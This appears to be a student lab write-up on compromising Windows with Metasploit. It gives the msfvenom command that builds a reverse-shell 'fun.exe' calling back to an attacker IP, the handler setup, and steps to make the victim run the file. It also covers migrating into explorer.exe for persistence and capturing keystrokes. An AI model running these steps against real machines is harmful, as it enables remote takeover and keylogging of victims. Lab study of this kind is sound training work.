# Compromising-windows-using-Metasploit
Compromising windows using Metasploit
# Metasploit
Compromising windows using Metasploit

# AIM:

To Compromise windows using Metasploit .

## DESIGN STEPS:

### Step 1:

Install kali linux either in partition or virtual box or in live mode

### Step 2:

Investigate on the various categories of tools as follows:

### Step 3:

Open terminal and try execute some kali linux commands

## EXECUTION STEPS AND ITS OUTPUT:

Find the attackers ip address using ifconfig
## OUTPUT:
![img](img/image1.png)


Create a malicious executable file fun.exe using msfvenom command
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.2 -f exe > fun.exe
## OUTPUT:
![img](img/image2.png)

copy the fun.exe into the apache /var/www/html folder
## OUTPUT:
![img](img/image3.png)


Start apache server
sudo systemctl apache2 start
## OUTPUT:
![img](img/image4.png)


Check the status of apache2
## OUTPUT:
![img](img/image5.png)



Invoke msfconsole:
## OUTPUT:
![img](img/image6.png)




Type help or a question mark "?" to see the list of all available commands you can use inside msfconsole.
## OUTPUT:
![img](img/image7.png)



Starting a command and control Server
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0

## OUTPUT:
![img](img/image8.png)




On the target Windows machine, open a Web browser and open this URL, replacing the IP address with the IP address of your Kali machine:
http://192.168.1.2/fun.exe  ( Replace IP address appropriately)
The file "fun.exe" downloads. 
## OUTPUT:
![img](img/image9.png)



Bypass any warning boxes, double-click the file, and allow it to run.
## OUTPUT:
![img](img/image10.png)



On kali/parrot give the command exploit
## OUTPUT:
![img](img/image11.png)



To see a list of processes, at the meterpreter > prompt, execute this command:
ps  ⇒ can see the fun.exe process running with pid 1156
## OUTPUT:
![img](img/image12.png)



The Metasploit shell is running inside the "fun.exe" process. If the user closes that process, or logs off, the connection will be lost.
To become more persistent, we'll migrate to a process that will last longer.
Let's migrate to the winlogon process.
At the meterpreter > prompt, execute this command:

migrate -N explorer.exe
## OUTPUT:
![img](img/image13.png)


at meterpreter > prompt, execute this command:
netstat
A list of network connections appears, including one to a remote port of 4444, as highlighted in the image below.
Notice the "PID/Program name" value for this connection, which is redacted 
## OUTPUT:
![img](img/image14.png)



Post Exploitation
The target is now owned. Following are meterpreter commands for key capturing in the target machine
keyscan_start	Begins capturing keys typed in the target. On the Windows target, open Notepad and type in some text, such as your name.
## OUTPUT:
![img](img/image15.png)




keyscan_dump	Shows the keystrokes captured so far
## OUTPUT:
![img](img/image16.png)


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.